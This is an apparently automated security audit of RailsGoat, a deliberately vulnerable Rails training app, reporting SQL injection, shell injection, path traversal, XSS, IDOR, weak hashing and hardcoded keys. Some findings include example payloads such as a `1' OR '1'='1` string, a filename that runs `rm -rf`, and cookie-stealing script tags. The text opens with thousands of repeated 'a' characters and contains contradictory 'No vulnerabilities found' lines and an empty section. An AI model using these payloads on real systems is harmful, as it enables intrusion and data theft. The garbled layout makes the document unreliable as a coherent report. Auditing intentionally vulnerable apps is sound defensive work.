aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa

## app/controllers/users_controller.rb

### [CRITICAL] SQL injection in `update` action
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```
      user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: `params[:user][:id]` is interpolated directly into a SQL string. An attacker can submit a crafted `user[id]` (e.g., `1' OR '1'='1` or a UNION/stacked payload depending on the adapter) to extract arbitrary rows or alter the query. This bypasses any intended scoping and can expose the entire users table or be leveraged for further actions.

### [HIGH] Arbitrary mass assignment in `create` (unauthenticated)
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```
    def user_params
      params.require(:user).permit!
    end
```
- **Explanation**: `permit!` permits every attribute passed in the `user` param. Since `create` is reachable without authentication (`skip_before_action :authenticated, only: [:new, :create]`), an attacker can create an account with privileged attributes (e.g., `admin: true`, or any other flag the model accepts) at signup time, granting themselves a privileged account.

### [HIGH] Privilege escalation via permitted `:admin` attribute
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```
    def user_params_without_password
      params.require(:user).permit(:email, :admin, :first_name, :last_name)
    end
```
- **Explanation**: `:admin` is explicitly permitted, so any authenticated user can submit `user[admin]=true` in the `update` action and become an administrator without any authorization check.

### [HIGH] Insecure direct object reference — update targets arbitrary user
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```
      user = User.where("id = '#{params[:user][:id]}'")[0]

      if user
        user.update(user_params_without_password)
```
- **Explanation**: The `update` action loads the target user solely from the client-supplied `params[:user][:id]` and never verifies it matches `current_user.id`. Any authenticated user can modify any other user's account (email, name, and — per the permitted `:admin` — their admin status).

### [MEDIUM] Password change without current-password verification
- **File**: `app/controllers/users_controller.rb:33`
- **CWE**: CWE-640
- **Evidence**:
```
        if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
          user.password = params[:user][:password]
        end
```
- **Explanation**: The password is changed based solely on the supplied new password and its confirmation, with no check of the user's existing password. An attacker who obtains a valid session (or any authenticated account, combined with the IDOR above) can take over the account by setting a new password.

_No vulnerabilities found._

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference / broken access control on user-supplied `user_id`
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The action loads a user purely from the caller-controlled `params[:user_id]` and has no check that the current authenticated user is allowed to view that user's work info. The only guard is exclusion of admins and non-existent users, so any authenticated user can pass any other (non-admin) user's ID and have that user's work info rendered to them. An attacker can enumerate user IDs (e.g., `/work_info?user_id=1`, `2`, `3`, ...) and harvest another user's data. The fix is to verify ownership or an explicit authorization rule (e.g., `@user == current_user` or an `authorize`/`can?` check) before rendering, and to return/halt after the redirect.

## app/models/benefits.rb

### [CRITICAL] Shell command injection in backup routine
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `system` is called with a single interpolated string, so the string is passed to a shell. `file.original_filename` is attacker-controlled (it is the client-supplied filename of the uploaded file), and `full_file_name` embeds it as well. A filename containing shell metacharacters (e.g. `x; rm -rf /tmp/...;`, `$(...)`, backticks) executes arbitrary commands as the application process. This yields full remote code execution on the host, including overwriting/deleting files and reading sensitive data.

### [HIGH] Path traversal via unsanitized upload filename
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` is concatenated directly into the target path without any sanitization or containment check. An attacker can submit an upload whose filename contains `../` segments (e.g. `../../config/database.yml` or `../../app/...`), causing `File.open(..., "wb+")` to create or overwrite arbitrary files writable by the app process, with attacker-controlled content. Combined with the fact that the file is stored under `public/`, this can also overwrite web-served files (e.g. an `.htaccess`-like payload or application code), leading to arbitrary file write and potential further code execution.

## app/models/user.rb

### [HIGH] Unsalted MD5 password hashing
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-328
- **Evidence**:
```
  def hash_password
    if will_save_change_to_password?
      self.password = Digest::MD5.hexdigest(self.password)
    end
  end
```
```
  if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: Passwords are stored as unsalted MD5 hex digests and verified by re-hashing the submitted password with the same unsalted MD5. MD5 is a fast, broken hash with no salt, so any database dump or backup can be cracked offline via rainbow tables / brute force, recovering plaintext passwords for all users. The `==` string comparison is also not constant-time. Impact: full credential compromise of the user base.

### [MEDIUM] User enumeration via distinct authentication exceptions
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
  user = find_by_email(email)
  raise "#{email} doesn't exist!" if !(user)
  if user.password == Digest::MD5.hexdigest(password)
    auth = user
  else
    raise "Incorrect Password!"
  end
```
- **Explanation**: The two failure paths raise different messages — "#{email} doesn't exist!" vs "Incorrect Password!" — letting an attacker enumerate which email addresses are registered by observing which error is returned. The raw, attacker-supplied email is also interpolated directly into the exception message, so it is echoed into logs/error pages, enabling log injection and content leakage. Impact: targeted credential-stuffing/phishing against known accounts.

### [MEDIUM] Auth token derived from sequential user id via reversible encryption, stored in plaintext
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330
- **Evidence**:
```
  def generate_token(column)
    loop do
      self[column] = Encryption.encrypt_sensitive_value(self.id)
      break unless User.exists?(column => self[column])
    end

    self.save!
  end
```
- **Explanation**: The `auth_token` is not a cryptographically random opaque secret; it is a reversible encryption of the sequential integer user id. The id space is low-entropy and predictable, so the token space is effectively bounded by the id space — if the encryption is deterministic or the key is ever exposed (it is used for reversible sensitive-data encryption), tokens are predictable/mintable for arbitrary users. The token is also persisted in plaintext in the DB, so any DB leak exposes live authentication credentials. Impact: forged tokens and account takeover.

### [LOW] Password presence validation bypassed by `if: :password` guard
- **File**: `app/models/user.rb:5`
- **CWE**: CWE-20
- **Evidence**:
```
  validates :password, presence: true,
                       confirmation: true,
                       length: {within: 6..40},
                       on: :create,
                       if: :password
```
- **Explanation**: The `if: :password` guard causes the entire validation block to be skipped whenever `password` is nil, so `presence: true` never fires — a user can be created with no password at all. Impact: passwordless accounts can be created, weakening authentication guarantees.

## app/models/work_info.rb



## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled `first_name`
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-supplied input (e.g., set during signup/profile update). Calling `.html_safe` marks the string as safe, disabling Rails' automatic HTML escaping, so any HTML/JavaScript in the name is rendered verbatim into the page. An attacker who can set their `first_name` (e.g., `<script>alert(document.cookie)</script>` or `<img src=x onerror=...>`) will execute arbitrary script in the browser of any user who views the page — stored/reflected XSS, enabling session theft, account takeover, or phishing. The fix is to remove `.html_safe` and let the default escaping apply (`<%= current_user.first_name %>`).

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via URL hash parameter (`document.write` of unsanitized input)
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
  83      try {
  84        var hashParam = location.hash.split("#")[1];
  85        if (hashParam) {
  86          var paramName = hashParam.split('=')[0];
  87          var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  88          // VULNERABLE: Directly writing user input to DOM
  89          document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
  90        }
  91      } catch(err) {
```
- **Explanation**: The value of the URL fragment (`location.hash`) is decoded and concatenated directly into an HTML string that is injected into the page via `document.write()`. No output encoding, sanitization, or `textContent` usage is applied. An attacker can craft a link such as `https://<app>/login#x=<img src=x onerror=alert(document.domain)>` (or `#x=<script>...</script>` / an event-handler payload) and trick a victim into visiting it. When the login page renders, the payload executes in the application's origin, letting the attacker run arbitrary JavaScript in the victim's session (e.g., hijacking the login flow, performing actions as the victim, exfiltrating page data, or phishing). Note that the hash is not transmitted to the server, so this is a client-side/DOM-based XSS, not a server-side reflection — but it is still fully exploitable against any user who opens the crafted URL. The fix is to never write the value as HTML (e.g., use `textContent` on a created element, or `escapeHtml()` before insertion).

_No other vulnerabilities found in this file._ The `params[:email]` and `params[:remember_me]` values are rendered through Rails' auto-escaped helpers (`text_field_tag`, `check_box_tag`), and the `hidden_field_tag :url, @url` value is also auto-escaped, so no injection is possible through those in this view.

## config/initializers/constants.rb

### [HIGH] Hardcoded access-token salt in source code
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used for access-token derivation is committed in plaintext in the repository. Anyone with read access to the source (or who obtains the repository, build artifacts, or deployment images) knows the exact salt, so tokens derived from it are predictable and not unique to the deployment. This defeats the purpose of a per-deployment/per-user salt and can allow predictable or replayable token generation, and undermines any authentication/authorization logic that relies on salted derivation. Secrets must be injected via environment variables or a secrets manager, not stored in source control.

### [HIGH] Hardcoded cryptographic initialization vector in source code
- **File**: `config/initializers/constants.rb:3`
- **CWE**: CWE-798
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The initialization vector is hardcoded in plaintext and shipped with the application. A fixed, public IV removes the unpredictability that encryption modes (e.g., CBC/CTR/GCM) rely on; ciphertext produced under a known IV can be correlated, and for modes that require a unique IV per message this enables known-plaintext/key-recovery style analysis and nonce reuse. The IV must be generated fresh per operation (and stored/transmitted with the ciphertext) or derived from a per-deployment secret held outside source control.

## config/initializers/key.rb

### [HIGH] Hard-coded encryption/signing key committed to source control
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798
- **Evidence**:
```
  else
    KEY = "123456789101112123456789101112123456789101112"
  end
```
- **Explanation**: The secret key is stored in plaintext in the repository. Anyone with access to the source tree (or a leaked copy of it) can use the same value to sign/forge tokens, cookies, or decrypt/verify data protected by it in non-production environments. The production branch also leaves the key unset with only a placeholder comment, so the secure path is not implemented; deployments that rely on this initializer are misconfigured or fail open to whatever key material is actually present.

## config/initializers/session_store.rb

### [HIGH] Session cookie readable by JavaScript (httponly disabled)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: Setting `httponly: false` removes the `HttpOnly` attribute from the session cookie, making it readable via `document.cookie` in the browser. Any XSS vulnerability (reflected, stored, or DOM-based) in the application can then exfiltrate the `_railsgoat_session` cookie and replay it to gain the attacker's control of the victim's authenticated session. The fix is to remove the `httponly: false` override (the default is `httponly: true`).

### [MEDIUM] Session cookie not marked Secure / transmitted over plain HTTP
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-614
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The cookie store is configured without `secure: true`, so the session cookie is sent over unencrypted HTTP connections. Anyone on the network path (attacker on the same LAN, hostile proxy, or compromised endpoint) can capture the cookie and hijack the session. In production the cookie should be marked `secure: true` (and the app should force HTTPS).

### [MEDIUM] Session data stored client-side in the cookie (signed, not encrypted)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-200
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: Using `:cookie_store` serializes the session into the cookie itself, which is only integrity-protected (signed), not encrypted. Any data placed in the session (e.g., user identifiers, roles, or other attributes) is readable by the client — and, given the `httponly: false` above, also by JavaScript. Sensitive session data should be stored server-side (e.g., a database or Redis-backed session store) with only an opaque session identifier kept in the cookie.

## openshift-configs/Dockerfile

### [HIGH] Base image is EOL and unpatched
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 and its underlying Debian base are end-of-life and no longer receive security fixes. The image ships known, unpatched CVEs in Ruby, OpenSSL, and system libraries, and it is not pinned to a digest, so the tag can be re-pointed to an arbitrary image. An attacker who can reach the application or the image registry can exploit known vulnerabilities in the runtime. Pin the image by digest and update to a supported Ruby/Debian base.

### [HIGH] Build context copied wholesale with no ignore file
- **File**: `openshift-configs/Dockerfile:8`
- **CWE**: CWE-200
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` copies the entire build context into the image. Unless a `.dockerignore` is present (none is shown), this bakes in secrets and sensitive artifacts — e.g. `.env`, `.git/`, credentials, private keys, CI tokens, or application data — into a layer that is pushed to the registry and readable by anyone with pull access. Use an explicit allowlist of files (`COPY` of specific paths) and add a `.dockerignore`.

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:10`
- **CWE**: CWE-250
- **Evidence**:
```
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never switches to an unprivileged user, so the container process runs as root (UID 0) by default. Any code execution in the application (e.g. via a dependency or a request-handling flaw) yields root inside the container, greatly increasing impact (filesystem access, ability to modify the image contents, lateral movement). Add a non-root `USER` directive and run the application as an unprivileged account.

### [LOW] Group-writable files with no least-privilege scoping
- **File**: `openshift-configs/Dockerfile:9`
- **CWE**: CWE-732
- **Evidence**:
```
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: Every file under `/myapp` is made group-writable (`g+rwX`). Combined with the root-run default and the broad copy above, this widens the set of principals able to modify application code/config in the image, weakening integrity protections. Prefer targeted writable directories (e.g. only a temp/cache path) and keep application files read-only.

_No vulnerabilities found._
